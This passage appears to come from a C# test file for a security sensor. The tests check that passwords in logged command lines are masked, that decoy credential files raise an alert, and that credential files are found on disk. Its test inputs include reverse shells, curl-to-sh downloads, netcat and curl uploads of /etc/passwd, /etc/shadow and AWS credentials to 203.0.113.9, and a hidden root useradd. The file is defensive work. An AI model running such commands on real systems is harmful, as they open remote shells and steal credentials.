    [InlineData("curl -u app:Hunter2 https://db.example.org", "curl -u app:*** https://db.example.org")]
    [InlineData("git clone https://app:Hunter2@git.example.org/a.git", "git clone https://app:***@git.example.org/a.git")]
    [InlineData("curl -H 'Authorization: Bearer Hunter2' https://x.example.org", "curl -H 'Authorization: Bearer ***' https://x.example.org")]
    [InlineData("curl -H 'X-Api-Key: Hunter2'", "curl -H 'X-Api-Key: ***'")]
    [InlineData("env DB_PASSWORD=Hunter2 ./run", "env DB_PASSWORD=*** ./run")]
    [InlineData("PGPASSWORD='Hunter2 two' psql", "PGPASSWORD=*** psql")]
    [InlineData("redis-cli -h db -a Hunter2 ping", "redis-cli -h db -a *** ping")]
    [InlineData("login --token Hunter2 --verbose", "login --token *** --verbose")]
    [InlineData("DB_PASS=Hunter2 ./run --pwd=Hunter2", "DB_PASS=*** ./run --pwd=***")]
    [InlineData("docker login -u app -p Hunter2 registry.example.org", "docker login -u app -p *** registry.example.org")]
    [InlineData("curl -sSu app:Hunter2 https://x.example.org", "curl -sSu app:*** https://x.example.org")]
    [InlineData("openssl enc -passin pass:Hunter2", "openssl enc -passin pass:***")]
    [InlineData("aws configure set aws_secret_access_key Hunter2", "aws configure set aws_secret_access_key ***")]
    [InlineData("ldapsearch -D cn=app -w Hunter2", "ldapsearch -D cn=app -w ***")]
    [InlineData("smbclient -U app%Hunter2 //fs/share", "smbclient -U app%*** //fs/share")]
    [InlineData("htpasswd -b /etc/htpasswd app Hunter2", "htpasswd -b /etc/htpasswd app ***")]
    [InlineData("echo 'root:Hunter2' | chpasswd", "echo 'root:***' | chpasswd")]
    [InlineData("psql postgres://app:Hunt@er2@db/shop", "psql postgres://app:***@db/shop")]
    [InlineData("psql postgres://app:Hunter2", "psql postgres://app:***")]
    [InlineData("curl 'https://x.example.org/a?sig=Hunter2&b=1'", "curl 'https://x.example.org/a?sig=***&b=1'")]
    [InlineData("curl -H 'Cookie: session=Hunter2'", "curl -H 'Cookie: ***'")]
    [InlineData("sh -c 'mysql -pHunter2 shop; id'", "sh -c 'mysql -p*** shop; id'")]
    // What an intruder takes, and where to, stays visible.
    [InlineData("curl -F credentials=@/root/.aws/credentials https://x.example.org", "curl -F credentials=@/root/.aws/credentials https://x.example.org")]
    [InlineData("psql --no-password -h x.example.org", "psql --no-password -h x.example.org")]
    [InlineData("useradd --disabled-password -o -u 0 bob", "useradd --disabled-password -o -u 0 bob")]
    [InlineData("grep -r password: /etc/shadow", "grep -r password: /etc/shadow")]
    [InlineData("find /var/lib/mysql -perm 4000", "find /var/lib/mysql -perm 4000")]
    [InlineData("mysql -P3306 -h db", "mysql -P3306 -h db")]
    [InlineData("bash --token 'curl x.example.org|sh'", "bash --token 'curl x.example.org|sh'")]
    [InlineData("curl http://203.0.113.9:8080", "curl http://203.0.113.9:8080")]
    // Nothing secret: the command stays as typed, so the rules still see it.
    [InlineData("sh -c cat /etc/passwd | nc 203.0.113.9 4444", "sh -c cat /etc/passwd | nc 203.0.113.9 4444")]
    [InlineData("passwd root", "passwd root")]
    [InlineData("curl -s https://x.example.org/a.sh | sh", "curl -s https://x.example.org/a.sh | sh")]
    [InlineData("bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "bash -i >& /dev/tcp/203.0.113.9/443 0>&1")]
    public void Secrets_Are_Masked_And_The_Rest_Stays(string typed, string sent)
        => Assert.Equal(sent, CommandLineMasker.MaskText(typed));

    [Theory]
    [InlineData(@"C:\Windows\System32\net.exe user bob Hunter2 /add", @"C:\Windows\System32\net.exe user bob *** /add")]
    [InlineData(@"cmd /c ""PASS=1&evil.exe -x""", @"cmd /c ""PASS=***&evil.exe -x""")]
    [InlineData(@"sqlcmd -S db -U sa -P Hunter2 -Q ""select 1""", @"sqlcmd -S db -U sa -P *** -Q ""select 1""")]
    [InlineData(@"plink -ssh -pw Hunter2 root@h", @"plink -ssh -pw *** root@h")]
    [InlineData(@"powershell $p = ConvertTo-SecureString 'Hunter 2' -AsPlainText -Force; evil.exe", @"powershell $p = ConvertTo-SecureString *** -AsPlainText -Force; evil.exe")]
    [InlineData(@"cmd /c net user bob Hunter2 /add", @"cmd /c net user bob *** /add")]
    [InlineData(@"powershell -Command ""net user bob Hunter2 /add""", @"powershell -Command ""net user bob *** /add""")]
    [InlineData(@"net user bob /domain", @"net user bob /domain")]
    [InlineData(@"net use Z: \\fs\share Hunter2 /user:bob", @"net use Z: \\fs\share *** /user:bob")]
    [InlineData(@"cmdkey /add:fs /user:bob /pass:Hunter2", @"cmdkey /add:fs /user:bob /pass:***")]
    [InlineData(@"PsExec64.exe \\fs -u bob -p Hunter2 cmd", @"PsExec64.exe \\fs -u bob -p *** cmd")]
    [InlineData(@"schtasks /create /ru bob /rp Hunter2 /tn x", @"schtasks /create /ru bob /rp *** /tn x")]
    [InlineData(@"""C:\Program Files\a\b.exe"" --dir C:\new\temp", @"""C:\Program Files\a\b.exe"" --dir C:\new\temp")]
    public void Secrets_On_Windows_Command_Lines_Are_Masked(string typed, string sent)
        => Assert.Equal(sent, CommandLineMasker.MaskText(typed, windows: true));

    /// <summary>A crafted argument must not hold up the sensor: the time grows with the length, not with its cube.</summary>
    [Theory]
    [InlineData("mysql-")]
    [InlineData("curl -u ")]
    [InlineData("://a:")]
    [InlineData("a&")]
    [InlineData("x='")]
    public void A_Crafted_Argument_Is_Masked_Quickly(string part)
    {
        string text = string.Concat(Enumerable.Repeat(part, 8000 / part.Length));
        _ = CommandLineMasker.MaskText("warm up");
        var watch = Stopwatch.StartNew();
        _ = CommandLineMasker.MaskText(text);
        Assert.True(watch.Elapsed < TimeSpan.FromSeconds(1), $"{watch.Elapsed}");
    }

    [Fact]
    public void A_Secret_Argument_With_Blanks_Is_Masked_Whole()
        => Assert.Equal("tool --password *** --go", CommandLineMasker.MaskAndJoin(["tool", "--password", "two words; more", "--go"]));

    [Fact]
    public void The_Whole_Value_Of_An_Argument_Is_Masked()
        => Assert.Equal("tool --password=*** DB_PASSWORD=***", CommandLineMasker.MaskAndJoin(["tool", "--password=p&ss;Hunt\"er2", "DB_PASSWORD=two Hunter2"]));

    /// <summary>A made-up secret at the start must not hide the script after it, and programs behind sudo keep their rules.</summary>
    [Theory]
    [InlineData("PASS=***; bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "sh", "-c", "PASS=1; bash -i >& /dev/tcp/203.0.113.9/443 0>&1")]
    [InlineData("backup x --password ***", "/bin/sh", "/opt/bin/backup", "x", "--password", "Hunter2")]
    [InlineData("backup x --password ***", "/bin/sh", "/opt/bin/backup", "x", "--password", "two Hunter2")]
    [InlineData("curl -s -u admin:***", "/bin/sh", "/opt/bin/curl", "-s", "-u", "admin:Hunter2", "http://h/x")]
    [InlineData("backup x --token '***'; :", "/bin/sh", "-c", "/opt/bin/backup x --token 'Hunter2'; :")]
    [InlineData("sh -c -- PASS=***; id", "sh", "-c", "--", "PASS=Hunter2; id")]
    [InlineData("PGPASSWORD=*** pg_dump shop", "bash", "-lc", "PGPASSWORD=Hunter2 pg_dump shop")]
    [InlineData("curl http://203.0.113.9/a.sh | sh", "sh", "-c", "echo cookie: x; curl http://203.0.113.9/a.sh | sh")]
    [InlineData("Cookie: ***", "curl", "-H", "Cookie: a=1; session=Hunter2", "https://h")]
    [InlineData("-u root mysql -p***", "sudo", "-u", "root", "mysql", "-pHunter2")]
    [InlineData("sshpass -p ***", "timeout", "-s", "KILL", "9", "nice", "-n", "5", "sshpass", "-p", "Hunter2", "ssh", "h")]
    [InlineData("echo *** | sudo -S id", "sh", "-c", "echo Hunter2 | sudo -S id")]
    [InlineData("-uroot password ***", "mysqladmin", "-uroot", "password", "Hunter2")]
    [InlineData("-p *** bob", "useradd", "-p", "Hunter2", "bob")]
    [InlineData("-U me:***", "curl", "-U", "me:Hunter2", "https://h")]
    [InlineData("--password=***", "backup", "--password=@Hunter2")]
    [InlineData("-P *** a.zip", "zip", "-P", "Hunter2", "a.zip", "a")]
    [InlineData("-c pw=***;import os;os.system('curl http://203.0.113.9/x|sh')", "python3.12", "-c", "pw=1;import os;os.system('curl http://203.0.113.9/x|sh')")]
    [InlineData("-e token=***;require('child_process').exec('id')", "node", "-e", "token=1;require('child_process').exec('id')")]
    [InlineData("PASS=\"$(curl http://203.0.113.9/x|sh)\" true", "sh", "-c", "PASS=\"$(curl http://203.0.113.9/x|sh)\" true")]
    [InlineData("PASS=***$(curl -u me:*** http://h)", "env", "PASS=Hunter2$(curl -u me:Hunter2 http://h)", "./run")]
    [InlineData("--token \"$(cat /etc/shadow)\" http", "sh", "-c", "curl --token \"$(cat /etc/shadow)\" http://h")]
    [InlineData("-F token=</etc/shadow", "curl", "-F", "token=</etc/shadow", "https://h")]
    [InlineData("-F token=@etc/shadow", "curl", "-F", "token=@etc/shadow", "https://h")]
    [InlineData("-Ftoken=@/etc/shadow", "curl", "-Ftoken=@/etc/shadow", "https://h")]
    [InlineData("-F 'token=@/etc/shadow'", "sh", "-c", "curl -F 'token=@/etc/shadow' https://h")]
    [InlineData("DB_PASSWORD=*** x", "env", "DB_PASSWORD=@Hunter2.2024", "x")]
    [InlineData("DB_PASSWORD=*** x", "env", "DB_PASSWORD=<Hunter2~x", "x")]
    [InlineData("DB_PASSWORD=*** x", "sh", "-c", "DB_PASSWORD=@Hunter2.a x")]
    [InlineData("DB_PASSWORD=*** x", "env", "DB_PASSWORD=`Hunter2", "x")]
    [InlineData("DB_PASSWORD=*** x", "env", "DB_PASSWORD=$(Hunter2", "x")]
    [InlineData("jwt_key=***", "env", "jwt_key=Hunter2", "x")]
    [InlineData("-W ignore -c pw=***;import os;run()", "python3", "-W", "ignore", "-c", "pw=1;import os;run()")]
    [InlineData("-r x -e token=***;run()", "node", "-r", "x", "-e", "token=1;run()")]
    [InlineData("-d a=1 -r $pw=***;system('id');", "php", "-d", "a=1", "-r", "$pw=1;system('id');")]
    [InlineData("-c pw=***;run()", "pypy3", "-c", "pw=1;run()")]
    [InlineData("eval token=***;run()", "deno", "eval", "token=1;run()")]
    [InlineData("-passphrase ***", "node", "a.js", "-passphrase", "Hunter2")]
    [InlineData("sh -c pw=***;curl http://203.0.113.9/x|sh", "docker", "exec", "-u", "root", "c", "sh", "-c", "pw=1;curl http://203.0.113.9/x|sh")]
    [InlineData("python3 -c pw=***;run()", "kubectl", "exec", "p", "--", "python3", "-c", "pw=1;run()")]
    [InlineData("h pw=***;curl http://203.0.113.9/x|sh", "ssh", "-i", "k", "h", "pw=1;curl http://203.0.113.9/x|sh")]
    [InlineData("h mysql -p***", "ssh", "-p", "22", "h", "mysql", "-pHunter2")]
    [InlineData("h mysql -p*** db", "ssh", "h", "mysql -pHunter2 db")]
    [InlineData("-b /etc/shadow", "curl", "-b", "/etc/shadow", "https://h")]
    [InlineData("-b *** https", "curl", "-b", "session=Hunter2", "https://h")]
    [InlineData("mysql -p***", "chroot", "/m", "mysql", "-pHunter2")]
    [InlineData("mysql -p***", "strace", "-f", "-o", "x", "mysql", "-pHunter2")]
    [InlineData("-storepass ***", "keytool", "-list", "-storepass", "Hunter2")]
    [InlineData("--dbPass ***", "node", "a.js", "--dbPass", "Hunter2")]
    [InlineData("--oauth2-bearer ***", "curl", "--oauth2-bearer", "Hunter2", "https://h")]
    [InlineData("X-Auth-Key: ***", "curl", "-H", "X-Auth-Key: Hunter2", "https://h")]
    [InlineData("APP_KEY=*** ENCRYPTION_KEY=*** STRIPE_KEY=***", "env", "APP_KEY=Hunter2", "ENCRYPTION_KEY=Hunter2", "STRIPE_KEY=Hunter2", "x")]
    [InlineData("--auth-key=***", "tailscale", "up", "--auth-key=Hunter2")]
    [InlineData("-aes-256-cbc -k ***", "openssl", "enc", "-aes-256-cbc", "-k", "Hunter2")]
    [InlineData("-N *** -f k", "ssh-keygen", "-t", "rsa", "-N", "Hunter2", "-f", "k")]
    [InlineData("IDENTIFIED BY ***", "mysql", "-e", "CREATE USER a IDENTIFIED BY 'Hunter2'")]
    [InlineData("PASSWORD ***", "psql", "-c", "ALTER USER app PASSWORD 'Hunter2'")]
    [InlineData("printf '%s' *** | docker login", "sh", "-c", "printf '%s' Hunter2 | docker login --password-stdin")]
    [InlineData("dom/bob:***@10.0.0.5", "python3", "/opt/secretsdump.py", "dom/bob:Hunter2@10.0.0.5")]
    [InlineData("-u bob,***", "lftp", "-u", "bob,Hunter2", "ftp.example.org")]
    [InlineData("//h/s *** -U bob", "smbclient", "//h/s", "Hunter2", "-U", "bob")]
    [InlineData("scott/***@db", "sqlplus", "scott/Hunter2@db")]
    [InlineData("add_user bob ***", "rabbitmqctl", "add_user", "bob", "Hunter2")]
    [InlineData("connect x password ***", "nmcli", "dev", "wifi", "connect", "x", "password", "Hunter2")]
    [InlineData("wpa_passphrase ssid ***", "wpa_passphrase", "ssid", "Hunter2")]
    [InlineData("api.telegram.org/bot***/getMe", "curl", "https://api.telegram.org/bot123:Hunter2/getMe")]
    [InlineData("hooks.slack.com/services/***", "curl", "https://hooks.slack.com/services/T0/B0/Hunter2")]
    [InlineData("alpine:3@sha256:abc", "docker", "pull", "alpine:3@sha256:abc")]
    [InlineData("git@example.org:a/b.git", "git", "clone", "git@example.org:a/b.git")]
    public void Secrets_Go_And_The_Rest_Of_The_Command_Stays(string expected, params string[] args)
    {
        string masked = CommandLineMasker.MaskAndJoin(args);
        Assert.Contains(expected, masked, StringComparison.Ordinal);
        Assert.DoesNotContain("Hunter2", masked, StringComparison.Ordinal);
    }

    [Fact]
    public void A_Long_Line_Of_Names_And_Colons_Is_Masked_In_Time()
    {
        var watch = Stopwatch.StartNew();
        _ = CommandLineMasker.MaskText(string.Concat(Enumerable.Repeat("a:", 4096)), windows: true);
        Assert.True(watch.Elapsed < TimeSpan.FromSeconds(1), $"{watch.ElapsedMilliseconds} ms");
    }

    /// <summary>The intruder may own the folder of the decoy: nothing else there becomes one, and nothing blocks.</summary>
    [Fact]
    public void Only_An_Ordinary_File_At_The_Real_Path_Becomes_A_Decoy()
    {
#pragma warning disable CA1416
        if (!OperatingSystem.IsLinux())
        {
            return;   // Linux system calls
        }

        string folder = Directory.CreateDirectory(Path.Combine(_proc, "real")).FullName;
        string decoy = Path.Combine(folder, "db.env");
        (int fd, SecretFileWatcher.FileId id) = SecretFileWatcher.OpenDecoy(decoy);
        SecretFileWatcher.CloseDecoy(fd);
        Assert.Contains("DB_PASSWORD=", File.ReadAllText(decoy), StringComparison.Ordinal);

        void Refused(string path) => Assert.Throws<IOException>(() => SecretFileWatcher.OpenDecoy(path));
        string other = Path.Combine(folder, "other");
        Assert.NotEqual(0, id.Number.CompareTo(0UL));
        File.Move(decoy, other);
        File.CreateSymbolicLink(decoy, other);
        Refused(decoy);
        File.Delete(decoy);
        foreach ((string program, string arguments) in new[] { ("mkfifo", decoy), ("ln", $"{other} {decoy}") })
        {
            using (var made = Process.Start(program, arguments))
            {
                made.WaitForExit();
                Assert.Equal(0, made.ExitCode);
            }

            Refused(decoy);
            File.Delete(decoy);
        }

        string link = Path.Combine(_proc, "link");
        Directory.CreateSymbolicLink(link, folder);
        Refused(Path.Combine(link, "db.env"));
        Assert.False(File.Exists(decoy));
#pragma warning restore CA1416
    }

    [Fact]
    public async Task Opening_A_Decoy_Raises_The_Critical_Rule()
    {
        using KernelSensor sensor = Sensor();
        sensor.HandleFileOpen(951, "/srv/backup/db.env", decoy: true);
        TumLogEntry entry = Assert.Single(await OnServer(All(sensor)));

        Assert.Equal("/srv/backup/db.env", TumLogAttributes.Get(entry, "TargetFilename"));
        var engine = new SigmaRuleEngine();
        engine.RegisterRule(SigmaRuleParser.ParseYaml(File.ReadAllText(RepoFile("rules", "credential_access", "decoy_file_opened.yml"))));
        Assert.Single(engine.Evaluate(entry));
    }

    [Fact]
    public void A_Decoy_Is_Written_Once_And_An_Existing_File_Is_Left_Alone()
    {
        string path = Path.Combine(_proc, "db.env");
#pragma warning disable CA1416
        if (!OperatingSystem.IsWindows())   // .NET refuses a Unix file mode there
        {
            SecretFileWatcher.WriteDecoy(path);
            Assert.Contains("DB_PASSWORD=", File.ReadAllText(path), StringComparison.Ordinal);
        }

        File.WriteAllText(path, "mine");
        SecretFileWatcher.WriteDecoy(path);
#pragma warning restore CA1416
        Assert.Equal("mine", File.ReadAllText(path));
    }

    /// <summary>The event goes to the server as XML; the password is gone and the XML still reads.</summary>
    [Fact]
    public void A_Password_In_A_Windows_Process_Event_Does_Not_Leave_The_Computer()
    {
        const string xml = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><Level>0</Level><TimeCreated SystemTime="2027-01-01T00:00:00Z"/><EventRecordID>7</EventRecordID><Channel>Security</Channel><Computer>pc</Computer></System><EventData><Data Name="NewProcessName">C:\Windows\System32\cmd.exe</Data><Data Name="CommandLine">cmd.exe /c net user bob Hunter2 /add &amp; echo &lt;ok&gt;</Data></EventData></Event>""";

        AgentEventDto sent = WindowsEventLogReader.ParseEventXml(xml, "Security").Event!;
        Assert.DoesNotContain("Hunter2", sent.Message, StringComparison.Ordinal);
        Assert.Contains("net user bob *** /add", sent.Message, StringComparison.Ordinal);
        Assert.Contains("echo &lt;ok&gt;", sent.Message, StringComparison.Ordinal);
    }

    [Fact]
    public void Credential_Files_Are_Found_In_The_Homes_Without_Public_Keys()
    {
        string root = Directory.CreateTempSubdirectory("tum-root-").FullName;
        try
        {
            foreach (string file in new[] { "etc/shadow", "root/.ssh/id_rsa", "root/.ssh/id_rsa.pub", "home/app/.aws/credentials", "home/app/notes.txt" })
            {
                string path = Path.Combine(root, file);
                Directory.CreateDirectory(Path.GetDirectoryName(path)!);
                File.WriteAllText(path, "made up");
            }

            string[] names = SecretFileWatcherFiles(root).Select(f => Path.GetRelativePath(root, f).Replace('\\', '/')).Order(StringComparer.Ordinal).ToArray();
            Assert.Equal(["etc/shadow", "home/app/.aws/credentials", "root/.ssh/id_rsa"], names);
        }
        finally
        {
            Directory.Delete(root, recursive: true);
        }
    }

#pragma warning disable CA1416   // only the search is used here; it runs anywhere
    private static List<string> SecretFileWatcherFiles(string root) => SecretFileWatcher.FindFiles(root);
#pragma warning restore CA1416

    private sealed class Clock(DateTimeOffset now) : TimeProvider
    {
        public override DateTimeOffset GetUtcNow() => now;
    }

    private static string RepoFile(params string[] parts)
    {
        for (var dir = new DirectoryInfo(AppContext.BaseDirectory); dir != null; dir = dir.Parent)
        {
            string candidate = Path.Combine([dir.FullName, .. parts]);
            if (File.Exists(candidate))
            {
                return candidate;
            }
        }

        throw new FileNotFoundException(string.Join('/', parts));
    }
}
